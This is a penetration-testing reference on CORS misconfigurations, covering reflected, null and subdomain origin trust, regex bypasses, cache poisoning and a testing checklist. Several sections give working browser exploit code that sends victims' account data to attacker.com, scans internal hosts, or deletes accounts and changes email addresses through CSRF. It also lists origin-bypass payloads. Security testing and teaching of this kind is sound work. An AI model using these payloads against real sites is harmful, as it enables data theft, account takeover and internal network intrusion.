# CORS Misconfiguration

## Summary

Cross-Origin Resource Sharing (CORS) is a browser mechanism that allows controlled access to resources across origins. When misconfigured, CORS policies can allow attacker-controlled websites to read sensitive data from authenticated API responses, perform state-changing actions, or access internal network resources through a victim's browser.

CORS misconfigurations are especially dangerous because:
- They bypass Same-Origin Policy (SOP) protections
- Exploitation requires only that the victim visits an attacker-controlled page
- Credentials (cookies, authorization headers) can be included in cross-origin requests
- Internal/private network resources become accessible from the public internet

## CORS Basics

### Simple Requests (No Preflight)

Requests that meet all of these are "simple" and bypass preflight:
- Methods: GET, HEAD, POST
- Headers: Accept, Accept-Language, Content-Language, Content-Type (only `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`)

### Preflight Requests

Non-simple requests (PUT, DELETE, custom headers, JSON Content-Type) trigger an OPTIONS preflight:

```http
OPTIONS /api/data HTTP/1.1
Host: target.com
Origin: https://attacker.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: Content-Type, Authorization
```

Server responds with allowed origins, methods, and headers:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Methods: GET, PUT, POST
Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Allow-Credentials: true
Access-Control-Max-Age: 86400
```

### Key Response Headers

| Header | Purpose |
|--------|---------|
| `Access-Control-Allow-Origin` | Which origins can read the response |
| `Access-Control-Allow-Credentials` | Whether cookies/auth are sent (`true`/absent) |
| `Access-Control-Allow-Methods` | Allowed HTTP methods |
| `Access-Control-Allow-Headers` | Allowed request headers |
| `Access-Control-Expose-Headers` | Response headers the browser can read |
| `Access-Control-Max-Age` | How long to cache preflight |

---

## Tools

| Tool | Description |
|------|-------------|
| [Corsy](https://github.com/s0md3v/Corsy) | CORS misconfiguration scanner |
| [CORScanner](https://github.com/chenjj/CORScanner) | Multi-threaded CORS misconfiguration detector |
| [cors-scanner](https://github.com/Santandersecurityresearch/corsair_scan) | Santander's CORS scanner |
| Burp Suite | Manual testing via Repeater + adding Origin header |
| curl | Quick manual checks |
| Browser DevTools | Network tab → check response headers |

### Quick Manual Check

```bash
# Test reflected origin
curl -s -I -H "Origin: https://evil.com" https://target.com/api/user | grep -i "access-control"

# Test null origin
curl -s -I -H "Origin: null" https://target.com/api/user | grep -i "access-control"

# Test subdomain
curl -s -I -H "Origin: https://evil.target.com" https://target.com/api/user | grep -i "access-control"

# Test with credentials
curl -s -I -H "Origin: https://evil.com" -b "session=abc123" https://target.com/api/user | grep -i "access-control"
```

---

## Reflected Origin (Most Common)

The server reflects whatever Origin the browser sends back in `Access-Control-Allow-Origin`:

```http
GET /api/account HTTP/1.1
Host: target.com
Origin: https://evil.com
Cookie: session=abc123
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true

{"username":"victim","email":"victim@target.com","apiKey":"secret123"}
```

### Exploitation

```html
<html>
<body>
<script>
fetch('https://target.com/api/account', {
    credentials: 'include'
})
.then(response => response.json())
.then(data => {
    // Exfiltrate stolen data
    fetch('https://attacker.com/steal', {
        method: 'POST',
        body: JSON.stringify(data)
    });
    document.getElementById('result').textContent = JSON.stringify(data);
});
</script>
<p id="result"></p>
</body>
</html>
```

---

## Null Origin Exploitation

Some servers trust `Origin: null`:

```http
GET /api/account HTTP/1.1
Host: target.com
Origin: null
Cookie: session=abc123
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

### When Does the Browser Send null Origin?

- Sandboxed iframes (`sandbox` attribute without `allow-same-origin`)
- Requests from `file://` protocol
- Cross-origin redirects
- Serialized data (data: URIs)

### Exploitation via Sandboxed Iframe

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/account', {
    credentials: 'include'
})
.then(r => r.json())
.then(data => {
    // Send to attacker
    new Image().src = 'https://attacker.com/steal?data=' + btoa(JSON.stringify(data));
});
</script>
"></iframe>
```

### Exploitation via data: URI Redirect

```html
<html>
<body>
<script>
// Redirect through data: URI to send null origin
location = "data:text/html,<script>fetch('https://target.com/api/account',{credentials:'include'}).then(r=>r.text()).then(d=>new Image().src='https://attacker.com/steal?d='+btoa(d))<\/script>";
</script>
</body>
</html>
```

---

## Subdomain Wildcard Trust

Server trusts any subdomain:

```http
Origin: https://anything.target.com → Reflected in ACAO
```

### Exploitation Chain: XSS on Subdomain → CORS Data Theft

If you find XSS on any subdomain (e.g., `blog.target.com`):

```
1. Find XSS on blog.target.com
2. XSS payload makes cross-origin request to api.target.com
3. CORS allows it because blog.target.com is a trusted subdomain
4. Sensitive data from api.target.com is exfiltrated
```

```html
<!-- Hosted on blog.target.com via XSS -->
<script>
fetch('https://api.target.com/api/account', {
    credentials: 'include'
})
.then(r => r.json())
.then(data => {
    fetch('https://attacker.com/steal', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});
</script>
```

---

## Regex Bypass

Servers often validate origins with flawed regex patterns.

### Suffix Matching

Server checks if origin ends with `target.com`:

```
Bypass: https://attackertarget.com ✓
Bypass: https://evil-target.com ✓
```

### Prefix Matching

Server checks if origin starts with `https://target.com`:

```
Bypass: https://target.com.evil.com ✓
Bypass: https://target.com-evil.com ✓
```

### Dot Escape Failure

Regex uses `.` without escaping (matches any character):

```
Pattern: target.com
Bypass: https://targetXcom.evil.com ✓
```

### Common Regex Bypass Payloads

```
https://target.com.evil.com
https://evil.target.com.evil.com
https://anytarget.com
https://target.com-evil.com
https://evil-target.com
https://targetcom.evil.com
https://target.com%60.evil.com
https://target.com_.evil.com
```

---

## Wildcard with Credentials

The CORS spec prevents `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true`. Browsers reject this combination.

However, some servers work around this by dynamically setting the origin:

```javascript
// Vulnerable server code (Node.js example)
app.use((req, res, next) => {
    res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
    res.setHeader('Access-Control-Allow-Credentials', 'true');
    next();
});
```

This is effectively a reflected origin vulnerability.

---

## Internal Network Access via CORS

A CORS misconfiguration on an external-facing server can allow an attacker to pivot into the internal network through the victim's browser:

```html
<script>
// Step 1: Victim's browser is inside the corporate network
// Step 2: Attacker's page makes requests to internal services

// Scan internal hosts
const internalHosts = ['192.168.1.1', '10.0.0.1', '172.16.0.1'];
const ports = [80, 443, 8080, 8443, 3000, 9200];

for (const host of internalHosts) {
    for (const port of ports) {
        fetch(`http://${host}:${port}/api/status`, {
            mode: 'cors',
            credentials: 'include'
        })
        .then(r => r.text())
        .then(data => {
            fetch('https://attacker.com/found', {
                method: 'POST',
                body: JSON.stringify({host, port, data})
            });
        })
        .catch(() => {});
    }
}
</script>
```

---

## CORS + CSRF Chain

When CORS allows credentialed cross-origin requests with methods like PUT/DELETE:

```html
<script>
// CORS allows DELETE from evil.com with credentials
fetch('https://target.com/api/account', {
    method: 'DELETE',
    credentials: 'include',
    headers: {
        'Content-Type': 'application/json'
    }
});
</script>
```

### CORS-Enabled JSON CSRF

```html
<script>
fetch('https://target.com/api/change-email', {
    method: 'POST',
    credentials: 'include',
    headers: {
        'Content-Type': 'application/json'
    },
    body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>
```

---

## Vary: Origin Cache Poisoning

If the server doesn't include `Vary: Origin` in responses, a CDN or reverse proxy may cache a CORS response (with a specific ACAO header) and serve it to all users:

```
1. Attacker requests: Origin: https://evil.com
2. Response: ACAO: https://evil.com (cached by CDN)
3. Legitimate user requests the same resource
4. CDN serves cached response with ACAO: https://evil.com
5. User's browser now allows evil.com to read the response
```

### Detection

```bash
# Request 1: Set a specific origin
curl -s -H "Origin: https://test1.com" https://target.com/api/public | head -20

# Request 2: Different origin, check if response is cached from Request 1
curl -s -H "Origin: https://test2.com" https://target.com/api/public | head -20

# If both show ACAO: https://test1.com → cache poisoning possible
```

---

## Testing Methodology

### Manual Testing Checklist

```
1. Send request with Origin: https://evil.com
   → Is it reflected in ACAO? With credentials?

2. Send request with Origin: null
   → Is null allowed? With credentials?

3. Send request with Origin: https://subdomain.target.com
   → Are subdomains trusted?

4. Send request with Origin: https://target.com.evil.com
   → Is regex validation flawed?

5. Send request with Origin: https://evil-target.com
   → Suffix matching bypass?

6. Check for Vary: Origin header
   → Missing? Cache poisoning possible.

7. Test preflight with custom headers/methods
   → Are dangerous methods (PUT/DELETE) allowed?

8. Test with no Origin header
   → Does ACAO: * appear? (less dangerous but still notable)

9. Check Access-Control-Expose-Headers
   → Are sensitive headers (Authorization, X-API-Key) exposed?
```

### Automated Scanning

```bash
# Corsy
python3 corsy.py -u https://target.com/api/account

# CORScanner
python3 cors_scan.py -u https://target.com -v

# Scan from URL list
python3 cors_scan.py -i urls.txt -t 20
```

### Burp Suite Testing

```
1. Add Origin header in Repeater
2. Test various origin values
3. Check "Match and Replace" to auto-add Origin to all requests
4. Use Burp Scanner's CORS checks (passive scan)
```

---

## References

- [PortSwigger - CORS](https://portswigger.net/web-security/cors)
- [PortSwigger - Exploiting CORS Misconfigurations](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
- [HackTricks - CORS Bypass](https://book.hacktricks.xyz/pentesting-web/cors-bypass)
- [PayloadsAllTheThings - CORS Misconfiguration](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CORS%20Misconfiguration)
- [OWASP - CORS](https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny)
- [MDN - CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [James Kettle - Exploiting CORS Misconfigurations](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
